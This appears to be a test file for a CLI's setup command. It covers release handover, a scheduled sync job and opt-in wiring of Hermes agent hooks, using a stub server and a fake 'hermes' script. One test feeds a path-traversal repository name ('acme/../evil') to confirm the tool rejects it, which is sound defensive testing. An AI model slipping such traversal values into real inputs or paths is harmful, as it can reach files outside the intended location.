    const { code, stdout } = await run(['setup', '--url', base, '--runtimes', 'claude-code', '--dry-run'], HOME, noSource)
    expect(code).toBe(0)
    expect(stdout).not.toContain('the instances serve')
    expect(stdout).toMatch(/would download v(?!0\.0\.1\b)\d+\.\d+\.\d+/)
    expect(existsSync(record)).toBe(false)
  })

  it('does not hand over again from a release that was itself handed over to', async () => {
    const base = await serve({ status: 'approved', version: '99.1.0', keys: [{ agentName: 'claude-code', key: 'sk_new' }] })
    const HOME = await home()
    const record = await stage(HOME, '99.1.0')
    const { stdout } = await run(
      ['setup', '--url', base, '--runtimes', 'claude-code', '--no-hooks', '--no-jobs'],
      HOME,
      { ...noSource, CAIRN_SETUP_HANDOVER: '99.1.0' },
    )
    expect(stdout).not.toContain('stub setup ran')
    expect(existsSync(record)).toBe(false)
  })
})

/**
 * Issue #110: a machine set up from a checkout (a private mirror, say) used to
 * be scheduled to sync from the public `main` regardless. The plan is what
 * install-cron would render — printed, never installed, because --install
 * would run real launchctl here.
 */
describe('cairn setup — the agent-files job', () => {
  const planned = async (extraEnv: Record<string, string> = {}) => {
    const base = await serve()
    const HOME = await home()
    const { writeFile } = await import('node:fs/promises')
    const script = join(HOME, 'sync.mjs')
    await writeFile(script, '')
    const result = await run(
      ['setup', '--url', base, '--runtimes', 'claude-code', '--no-hooks', '--dry-run'],
      HOME,
      { CAIRN_SYNC_SCRIPT: script, CAIRN_NODE_PATH: process.execPath, CAIRN_LOG_DIR: HOME, ...extraEnv },
    )
    // One shape for both backends: plist <string>s and crontab quotes alike.
    const words = result.stdout.replace(/<\/?string>/g, ' ').replace(/'/g, ' ').replace(/\s+/g, ' ')
    return { ...result, words, base }
  }

  it('schedules the CAIRN_SETUP_SOURCE checkout, and the runtimes it was given', async () => {
    const { code, words } = await planned()
    expect(code).toBe(0)
    expect(words).toContain(`--source ${REPO} --runtimes claude-code`)
    expect(words).not.toContain('raw.githubusercontent.com')
  })

  it('says what the job overwrites, how often, from where, and how to skip it', async () => {
    const { stdout } = await planned()
    expect(stdout).toContain('agent-files keeps ~/.local/bin/cairn, ~/.cairn/hooks and the skill')
    expect(stdout).toContain(`${REPO} (CAIRN_SETUP_SOURCE)`)
    expect(stdout).toMatch(/every 15 minutes and at login|hourly/)
    expect(stdout).toContain('--no-jobs skips it')
  })

  it('refuses a CAIRN_REPO that is not <owner>/<name>', async () => {
    const { code, stderr } = await planned({ CAIRN_REPO: 'acme/../evil' })
    expect(code).not.toBe(0)
    expect(stderr).toContain('is not <owner>/<name>')
  })
})

/**
 * CAIRN-330: setup wired Hermes's pre_llm_call hook wherever `hermes` was on
 * PATH, with no key paired for it, even with `--runtimes claude-code`. A fake
 * `hermes` records every call and keeps the hooks it is given, so the real
 * installer's write-then-read-back check passes.
 */
describe('cairn setup — Hermes only on request', () => {
  const withHermes = async () => {
    const { mkdir, writeFile, chmod } = await import('node:fs/promises')
    const HOME = await home()
    const bin = join(HOME, 'bin')
    await mkdir(bin)
    await mkdir(join(HOME, '.claude'))
    const log = join(HOME, 'hermes.log')
    const store = join(HOME, 'hermes-hooks.json')
    await writeFile(join(bin, 'hermes'), [
      '#!/bin/sh',
      `echo "$*" >> "${log}"`,
      `if [ "$1 $2" = "config get" ]; then cat "${store}" 2>/dev/null || echo '{}'; fi`,
      `if [ "$1 $2" = "config set" ]; then printf '%s' "$5" > "${store}"; fi`,
      '',
    ].join('\n'))
    await chmod(join(bin, 'hermes'), 0o755)
    const calls = async () => (await readFile(log, 'utf8').catch(() => '')).split('\n').filter(Boolean)
    return { HOME, env: { PATH: `${bin}:${process.env.PATH}` }, calls }
  }
  const keys = [{ agentName: 'claude-code', key: 'sk_claude' }, { agentName: 'hermes', key: 'sk_hermes' }]

  it('does not wire Hermes when it was not chosen, and says how to add it', async () => {
    const base = await serve({ status: 'approved', keys })
    const { HOME, env, calls } = await withHermes()
    const { code, stdout } = await run(['setup', '--url', base, '--no-jobs', '--no-herdr'], HOME, env)
    expect(code, stdout).toBe(0)
    expect(stdout).toContain('✓ runtimes  claude-code (detected) — only these get keys, hooks and skills')
    expect(stdout).toContain('– hermes    found on PATH, not set up')
    expect(stdout).toContain('--runtimes claude-code,hermes')
    expect(stdout).toContain('Hermes Agent by Nous Research: not in --runtimes — skipped')
    expect((await calls()).filter((c) => c.startsWith('config set'))).toEqual([])
  })

  it('wires Hermes when --runtimes names it', async () => {
    const base = await serve({ status: 'approved', keys })
    const { HOME, env, calls } = await withHermes()
    const { code, stdout } = await run(['setup', '--url', base, '--runtimes', 'claude-code,hermes', '--no-jobs', '--no-herdr'], HOME, env)
    expect(code, stdout).toBe(0)
    expect(stdout).not.toContain('found on PATH, not set up')
    expect(stdout).toContain('Hermes Agent by Nous Research: pre_llm_call (briefing on first turn)')
    expect((await calls()).some((c) => c.startsWith('config set --force hooks'))).toBe(true)
    expect(await readFile(join(HOME, '.cairn', 'env'), 'utf8')).toContain('CAIRN_API_KEY_HERMES=sk_hermes')
  })

  it('ends with what to do next and how to undo each step', async () => {
    const base = await serve({ status: 'approved', keys })
    const { HOME, env } = await withHermes()
    const { stdout } = await run(['setup', '--url', base, '--no-jobs', '--no-herdr'], HOME, env)
    expect(stdout.split('\n')[0]).toMatch(/^cairn setup: connects this machine to Cairn/)
    expect(stdout).toContain('cairn setup --dry-run shows the plan without changing anything')
    expect(stdout).toContain('– jobs      skipped (--no-jobs) · re-run without it to install the agent-files job')
    expect(stdout).toContain('Next: restart your agent sessions so they load the hooks.')
    expect(stdout).toContain('it is the upgrade path')
    expect(stdout).toMatch(/To undo:\n {2}job {5}node .*install-cron\.mjs --remove --only agent-files/)
    expect(stdout).toContain(`${base}/settings/keys`)
    // Only claude-code was set up: nothing about Codex's files (CAIRN-332).
    expect(stdout).toContain('  hooks   delete the entries naming ~/.cairn/hooks in ~/.claude/settings.json\n')
    expect(stdout).toContain('skill: rm -r ~/.claude/skills/cairn\n')
    expect(stdout).not.toContain('~/.codex/hooks.json')
  })
})
